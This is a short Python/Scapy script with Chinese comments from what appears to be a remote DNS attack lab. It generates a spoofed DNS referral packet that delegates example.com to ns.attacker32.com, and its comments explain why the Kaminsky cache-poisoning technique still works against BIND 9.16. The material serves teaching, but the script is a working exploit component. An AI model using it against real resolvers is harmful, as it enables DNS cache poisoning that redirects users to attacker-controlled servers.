#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 远程 DNS 攻击 Task 3：生成"推荐(referral)型"伪造应答模板 ip_resp.bin
-----------------------------------------------------------------------------
为什么不是"带答案的应答"：
  BIND 9.16 会忽略正向应答里附带的 Authority 段，只把正向应答当成普通答案；
  只有"推荐"（ancount=0、nscount=1、aa=0）才会被当作委派信息写进缓存。
  这正是 Kaminsky 攻击在当代 BIND 上仍然有效的写法。

报文结构（偏移量）：
  偏移 12 : 源 IP（C 程序改成 example.com 的真实权威服务器）
  偏移 28 : 事务 ID
  偏移 41 : Question 里的随机名字（5 个字母）
  （没有 Answer 段，所以不再需要改偏移 64）

运行：python3 gen_dns_response.py
"""
from scapy.all import *

NAME   = "aaaaa.example.com"      # C 程序只改前 5 个字母
TARGET = "10.9.0.53"

# IP 校验和置 0：C 程序会改源 IP，让内核每次发送时重算
ip  = IP(dst=TARGET, src="1.2.3.4", chksum=0)
udp = UDP(dport=33333, sport=53, chksum=0)   # 33333 = 本地 DNS 的固定源端口

qd = DNSQR(qname=NAME)

# 推荐应答：没有答案，只有一条 NS 记录，aa=0
ns = DNSRR(rrname="example.com", type="NS",
           rdata="ns.attacker32.com", ttl=259200)

dns = DNS(id=0xAAAA, aa=0, rd=0, qr=1,
          qdcount=1, ancount=0, nscount=1, arcount=0,
          qd=qd, ns=ns)

pkt = ip / udp / dns
with open("ip_resp.bin", "wb") as f:
    f.write(bytes(pkt))

print("[+] ip_resp.bin 已生成（推荐型），共 %d 字节" % len(bytes(pkt)))
pkt.show()
